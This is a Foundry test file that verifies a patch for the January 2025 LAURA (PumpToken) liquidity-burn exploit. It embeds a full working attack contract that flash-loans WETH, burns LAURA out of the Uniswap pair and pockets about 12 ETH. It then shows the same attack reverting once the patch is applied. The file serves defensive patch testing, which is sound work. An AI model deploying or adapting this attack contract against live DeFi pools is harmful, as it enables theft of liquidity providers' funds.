// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.13;

import "forge-std/Test.sol";

// Patch verification for the LAURA (PumpToken) exploit of Jan 2025.
//
// The fix (patch/fix.diff): removeLiquidityWhenKIncreases() starts with
// `require(bondingCurve, ...)`, the condition its only internal caller (the transfer hook)
// already checks. LAURA had graduated before the attack (bondingCurve == false), so the
// public entry point can no longer burn LAURA out of the LAURA/WETH pair.
//
// LAURA (0x05641e…) is an EIP-1167 clone; the code it delegatecalls is the PumpToken
// implementation at 0x539d5407…, which is what gets etched. patch/runtime/<address>.hex is
// the patched source (patch/src/contracts/PumpToken.sol) compiled with the on-chain
// contract's exact compiler settings by crypto-training's scripts/build-poc-patch.mjs, the
// same code the EVM Playground runs in "Patched" mode.
//
// Run offline: _shared/run_poc.sh 2025-01-LAURAToken_exp --match-path test/LAURAToken_patch.sol -vv

interface ILauraPatchToken {
    function approve(address spender, uint256 amount) external returns (bool);
    function transfer(address to, uint256 amount) external returns (bool);
    function transferFrom(address from, address to, uint256 amount) external returns (bool);
    function balanceOf(address account) external view returns (uint256);
    function removeLiquidityWhenKIncreases() external;
    function bondingCurve() external view returns (bool);
    function withdraw(uint256 wad) external;
    function deposit() external payable;
    function token0() external view returns (address);
    function getReserves() external view returns (uint112, uint112, uint32);
    function sync() external;
    function flashLoan(address recipient, address[] memory tokens, uint256[] memory amounts, bytes memory userData)
        external;
    function swapExactTokensForTokensSupportingFeeOnTransferTokens(
        uint256 amountIn,
        uint256 amountOutMin,
        address[] memory path,
        address to,
        uint256 deadline
    ) external;
    function addLiquidity(
        address tokenA,
        address tokenB,
        uint256 amountADesired,
        uint256 amountBDesired,
        uint256 amountAMin,
        uint256 amountBMin,
        address to,
        uint256 deadline
    ) external returns (uint256 amountA, uint256 amountB, uint256 liquidity);
    function removeLiquidity(
        address tokenA,
        address tokenB,
        uint256 liquidity,
        uint256 amountAMin,
        uint256 amountBMin,
        address to,
        uint256 deadline
    ) external returns (uint256 amountA, uint256 amountB);
}

address constant P_ROUTER = 0x7a250d5630B4cF539739dF2C5dAcb4c659F2488D;
address constant P_WETH = 0xC02aaA39b223FE8D0A0e5C4F27eAD9083C756Cc2;
address constant P_PAIR = 0xb292678438245Ec863F9FEa64AFfcEA887144240;
address constant P_VAULT = 0xBA12222222228d8Ba445958a75a0704d566BF2C8;
address constant P_LAURA = 0x05641E33Fd15BAf819729dF55500b07b82Eb8E89;
address constant P_PUMP_IMPL = 0x539D54074E052ae82de4936Ae6BB213AB773559E;
uint256 constant P_LOAN_AMOUNT = 30000 ether;
uint256 constant P_MAGIC_NUMBER = 11526249223479392795400;

/// The DeFiHackLabs attack from test/LAURAToken_exp.sol (AttackerC0 + AttackerC1), flattened
/// into one contract with run() as the entry point, as the Playground's synthetic exploit does.
/// Steps, amounts and order are unchanged; the ETH profit is forwarded to msg.sender.
contract LauraPatchAttacker {
    function run() external {
        ILauraPatchToken(P_WETH).approve(P_ROUTER, type(uint256).max);
        address laura = ILauraPatchToken(P_PAIR).token0();
        ILauraPatchToken(laura).approve(P_ROUTER, type(uint256).max);

        address[] memory tokens = new address[](1);
        tokens[0] = P_WETH;
        uint256[] memory amounts = new uint256[](1);
        amounts[0] = P_LOAN_AMOUNT;
        ILauraPatchToken(P_VAULT).flashLoan(
            address(this), tokens, amounts, hex"000000000000000000000000b292678438245ec863f9fea64affcea887144240"
        );

        uint256 bal0 = ILauraPatchToken(P_WETH).balanceOf(address(this));
        ILauraPatchToken(P_WETH).withdraw(bal0);
        (bool success,) = msg.sender.call{value: bal0}("");
        require(success, "Not success");
    }

    function receiveFlashLoan(address[] memory, uint256[] memory, uint256[] memory, bytes memory) external {
        address laura = ILauraPatchToken(P_PAIR).token0();
        address[] memory path = new address[](2);
        path[0] = P_WETH;
        path[1] = laura;
        ILauraPatchToken(P_ROUTER).swapExactTokensForTokensSupportingFeeOnTransferTokens(
            P_MAGIC_NUMBER, 0, path, address(this), type(uint256).max
        );

        uint256 bal2 = ILauraPatchToken(laura).balanceOf(address(this));
        ILauraPatchToken(P_ROUTER).addLiquidity(
            laura, P_WETH, bal2, P_MAGIC_NUMBER, 0, 0, address(this), type(uint256).max
        );

        ILauraPatchToken(laura).removeLiquidityWhenKIncreases(); // the burn
        ILauraPatchToken(P_PAIR).approve(P_ROUTER, type(uint256).max);
        uint256 bal3 = ILauraPatchToken(P_PAIR).balanceOf(address(this));
        ILauraPatchToken(P_ROUTER).removeLiquidity(laura, P_WETH, bal3, 0, 0, address(this), type(uint256).max);

        uint256 bal4 = ILauraPatchToken(laura).balanceOf(address(this));
        path[0] = laura;
        path[1] = P_WETH;
        ILauraPatchToken(P_ROUTER).swapExactTokensForTokensSupportingFeeOnTransferTokens(
            bal4, 0, path, address(this), type(uint256).max
        );
        ILauraPatchToken(P_WETH).transfer(P_VAULT, P_LOAN_AMOUNT);
    }

    receive() external payable {}
}

contract LAURATokenPatchTest is Test {
    string constant PATCHED_RUNTIME = "patch/runtime/0x539d54074e052ae82de4936ae6bb213ab773559e.hex";
    bytes32 constant BONDING_CURVE_SLOT = bytes32(uint256(8)); // ERC20 0-4, Ownable 5, imageUrl 6, description 7
    uint256 constant INITIAL_UNISWAP_K = 20_000_000e18 * 5e18;

    ILauraPatchToken constant LAURA = ILauraPatchToken(P_LAURA);
    ILauraPatchToken constant WETH = ILauraPatchToken(P_WETH);
    ILauraPatchToken constant PAIR = ILauraPatchToken(P_PAIR);

    address attacker = makeAddr("attacker");

    function setUp() public {
        vm.createSelectFork("http://127.0.0.1:8545", 21_529_888 - 1);
        vm.label(P_LAURA, "LAURA");
        vm.label(P_PUMP_IMPL, "PumpToken impl");
        vm.label(P_PAIR, "LAURA/WETH pair");
    }

    function _applyPatch() internal {
        vm.etch(P_PUMP_IMPL, vm.parseBytes(vm.trim(vm.readFile(PATCHED_RUNTIME))));
    }

    /// CREATE2 with a fixed salt: the fork state already has code at the test contract's
    /// first CREATE address (the original testPoC() fails on that CreateCollision).
    function _deployAttacker() internal returns (LauraPatchAttacker) {
        return new LauraPatchAttacker{salt: keccak256("LAURA patch test")}();
    }

    function _reserves() internal view returns (uint256 laura, uint256 weth) {
        (uint112 r0, uint112 r1,) = PAIR.getReserves(); // token0 = LAURA, token1 = WETH
        return (r0, r1);
    }

    /// Control: on the original code the attack drains the pool's WETH (12.34 ETH profit).
    function test_vulnerable_exploitDrainsPool() public {
        assertFalse(LAURA.bondingCurve(), "LAURA had graduated before the attack");
        (, uint256 wethBefore) = _reserves();
        LauraPatchAttacker att = _deployAttacker();
        vm.prank(attacker);
        att.run();
        (, uint256 wethAfter) = _reserves();
        emit log_named_decimal_uint("vulnerable: attacker profit (ETH)", attacker.balance, 18);
        emit log_named_decimal_uint("vulnerable: pair WETH before", wethBefore, 18);
        emit log_named_decimal_uint("vulnerable: pair WETH after", wethAfter, 18);
        assertEq(attacker.balance, 12340357077284305206, "same profit as the incident");
        assertLt(wethAfter, wethBefore, "pool lost WETH");
    }

    /// The patched contract: the same attack reverts at the burn and the pool keeps everything.
    function test_patched_exploitBlocked() public {
        _applyPatch();
        (uint256 lauraBefore, uint256 wethBefore) = _reserves();
        uint256 pairLauraBal = LAURA.balanceOf(P_PAIR);
        uint256 pairWethBal = WETH.balanceOf(P_PAIR);

        LauraPatchAttacker att = _deployAttacker();
        vm.prank(attacker);
        vm.expectRevert(bytes("K maintenance only runs on the bonding curve"));
        att.run();

        (uint256 lauraAfter, uint256 wethAfter) = _reserves();
        emit log_named_decimal_uint("patched: attacker profit (ETH)", attacker.balance, 18);
        emit log_named_decimal_uint("patched: pair WETH reserve after", wethAfter, 18);
        emit log_named_decimal_uint("patched: pair LAURA reserve after", lauraAfter, 18);
        assertEq(attacker.balance, 0, "no profit");
        assertEq(lauraAfter, lauraBefore, "LAURA reserve unchanged");
        assertEq(wethAfter, wethBefore, "WETH reserve unchanged");
        assertEq(LAURA.balanceOf(P_PAIR), pairLauraBal, "no LAURA burned from the pair");
        assertEq(WETH.balanceOf(P_PAIR), pairWethBal, "pool keeps its WETH");
    }

    /// After graduation nobody can shrink the pair's LAURA balance, even with K far above the
    /// trigger; an outside LP gets back what the pool math gives, not the pool's WETH.
    function test_patched_graduatedPoolCannotBeBurned() public {
        _applyPatch();
        // Push K above 1.05 * INITIAL_UNISWAP_K with an honest WETH donation + sync.
        deal(P_WETH, address(this), 100 ether);
        WETH.transfer(P_PAIR, 100 ether);
        PAIR.sync();
        (uint256 lauraR, uint256 wethR) = _reserves();
        assertGt(lauraR * wethR, 105 * INITIAL_UNISWAP_K / 100, "K above the trigger");

        vm.expectRevert(bytes("K maintenance only runs on the bonding curve"));
        LAURA.removeLiquidityWhenKIncreases();
        assertEq(LAURA.balanceOf(P_PAIR), lauraR, "pair balance untouched");
    }

    /// Ordinary trading on the graduated pool still works on the patched token: buy, transfer, sell.
    function test_patched_tradingStillWorks() public {
        _applyPatch();
        address alice = makeAddr("alice");
        address bob = makeAddr("bob");
        deal(P_WETH, alice, 1 ether);

        vm.startPrank(alice);
        WETH.approve(P_ROUTER, type(uint256).max);
        LAURA.approve(P_ROUTER, type(uint256).max);
        address[] memory path = new address[](2);
        path[0] = P_WETH;
        path[1] = P_LAURA;
        ILauraPatchToken(P_ROUTER).swapExactTokensForTokensSupportingFeeOnTransferTokens(
            1 ether, 0, path, alice, block.timestamp
        );
        uint256 bought = LAURA.balanceOf(alice);
        assertGt(bought, 0, "buy works");

        LAURA.transfer(bob, bought / 2); // plain transfer runs the transfer hook
        assertEq(LAURA.balanceOf(bob), bought / 2, "transfer works");

        path[0] = P_LAURA;
        path[1] = P_WETH;
        ILauraPatchToken(P_ROUTER).swapExactTokensForTokensSupportingFeeOnTransferTokens(
            LAURA.balanceOf(alice), 0, path, alice, block.timestamp
        );
        vm.stopPrank();
        emit log_named_decimal_uint("patched: LAURA bought for 1 WETH", bought, 18);
        emit log_named_decimal_uint("patched: WETH back from selling half", WETH.balanceOf(alice), 18);
        assertGt(WETH.balanceOf(alice), 0, "sell works");
        assertEq(LAURA.balanceOf(alice), 0);
    }

    /// While the bonding curve is active the K maintenance still does its job: with K pushed
    /// above the trigger, a call trims the pair's LAURA back so K returns to INITIAL_UNISWAP_K.
    function test_patched_curvePhaseKMaintenanceStillWorks() public {
        _applyPatch();
        assertEq(uint256(vm.load(P_LAURA, BONDING_CURVE_SLOT)), 0, "slot 8 holds bondingCurve = false");
        vm.store(P_LAURA, BONDING_CURVE_SLOT, bytes32(uint256(1)));
        assertTrue(LAURA.bondingCurve(), "bondingCurve now true");

        deal(P_WETH, address(this), 100 ether);
        WETH.transfer(P_PAIR, 100 ether);
        PAIR.sync();
        (uint256 lauraR, uint256 wethR) = _reserves();
        uint256 k = lauraR * wethR;
        assertGt(k, 105 * INITIAL_UNISWAP_K / 100, "K above the trigger");

        LAURA.removeLiquidityWhenKIncreases();
        (uint256 lauraAfter, uint256 wethAfter) = _reserves();
        assertEq(lauraAfter, lauraR - lauraR * (k - INITIAL_UNISWAP_K) / k, "burns the excess as designed");
        assertEq(wethAfter, wethR);
        assertApproxEqRel(lauraAfter * wethAfter, INITIAL_UNISWAP_K, 1e12, "K back at INITIAL_UNISWAP_K");
    }
}
